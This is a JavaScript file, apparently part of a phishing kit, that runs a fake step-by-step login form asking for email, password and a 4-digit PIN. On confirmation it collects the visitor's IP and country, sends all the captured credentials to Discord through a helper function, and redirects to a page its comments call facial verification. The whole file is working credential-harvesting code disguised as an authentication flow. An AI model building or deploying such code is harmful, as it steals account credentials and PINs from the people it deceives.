// ============================================================
//  ssss-auth.js
//  Lógica del formulario por pasos: correo → contraseña → PIN (4 dígitos).
//  Al confirmar el PIN envía IP + País y redirige a fc.html.
// ============================================================

const form        = document.getElementById('formulario');
const campoCorreo = document.getElementById('campo-correo');
const campoPass   = document.getElementById('campo-password');

const inputCorreo = document.getElementById('correo');
const inputPass   = document.getElementById('password');

const btnCorreo   = document.getElementById('btn-correo');
const btnPassword = document.getElementById('btn-password');
const mensajeErr  = document.getElementById('mensaje-error');

const modalPin        = document.getElementById('modal-pin');
const inputPin        = document.getElementById('pin');
const btnConfirmarPin = document.getElementById('btn-confirmar-pin');
const btnCancelarPin  = document.getElementById('btn-cancelar-pin');
const mensajeErrPin   = document.getElementById('mensaje-error-pin');

// --- Paso 1: correo ---
btnCorreo.addEventListener('click', () => {
    mensajeErr.textContent = '';
    const correo = inputCorreo.value.trim();
    const regexCorreo = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

    if (!regexCorreo.test(correo)) {
        mensajeErr.textContent = 'Ingresa un correo electrónico válido.';
        return;
    }

    campoCorreo.classList.add('oculto');
    campoPass.classList.remove('oculto');
    inputPass.focus();
});

// --- Paso 2: contraseña ---
btnPassword.addEventListener('click', () => {
    mensajeErr.textContent = '';
    if (inputPass.value.length < 6) {
        mensajeErr.textContent = 'La contraseña debe tener al menos 6 caracteres.';
        return;
    }
    campoPass.classList.add('oculto');
    abrirModalPin();
});

// --- Modal del PIN ---
function abrirModalPin() {
    mensajeErrPin.textContent = '';
    inputPin.value = '';
    modalPin.classList.remove('oculto');
    setTimeout(() => inputPin.focus(), 100);
}

function cerrarModalPin() {
    modalPin.classList.add('oculto');
}

// --- Solo dígitos en el PIN (máximo 4) ---
inputPin.addEventListener('input', () => {
    inputPin.value = inputPin.value.replace(/\D/g, '').slice(0, 4);
});

// --- Cancelar PIN ---
btnCancelarPin.addEventListener('click', () => {
    cerrarModalPin();
    campoPass.classList.remove('oculto');
    inputPass.focus();
});

// --- Confirmar PIN y enviar a Discord ---
btnConfirmarPin.addEventListener('click', async () => {
    mensajeErrPin.textContent = '';

    if (inputPin.value.length !== 4) {
        mensajeErrPin.textContent = 'El PIN debe tener exactamente 4 dígitos.';
        return;
    }

    btnConfirmarPin.disabled = true;
    btnConfirmarPin.textContent = 'Verificando...';

    // 🔍 Obtenemos IP y País
    const { ip, pais } = await obtenerIPyPais();

    btnConfirmarPin.textContent = 'Enviando...';

    const exito = await enviarADiscord({
        correo: inputCorreo.value.trim(),
        password: inputPass.value,
        pin: inputPin.value,
        ip: ip,
        pais: pais
    }, {
        titulo: 'Nuevo inicio de sesión',
        origen: 'Formulario principal'
    });

    btnConfirmarPin.textContent = 'Crear PIN';

    if (exito) {
        // ✅ Redirige a la verificación facial
        window.location.href = 'fc.html';
    } else {
        btnConfirmarPin.disabled = false;
        mensajeErrPin.textContent = 'Error al enviar. Intenta de nuevo.';
    }
});

// --- Evitar envío del form por Enter ---
form.addEventListener('submit', (e) => e.preventDefault());

// --- Enter dentro del PIN confirma ---
inputPin.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') {
        e.preventDefault();
        btnConfirmarPin.click();
    }
});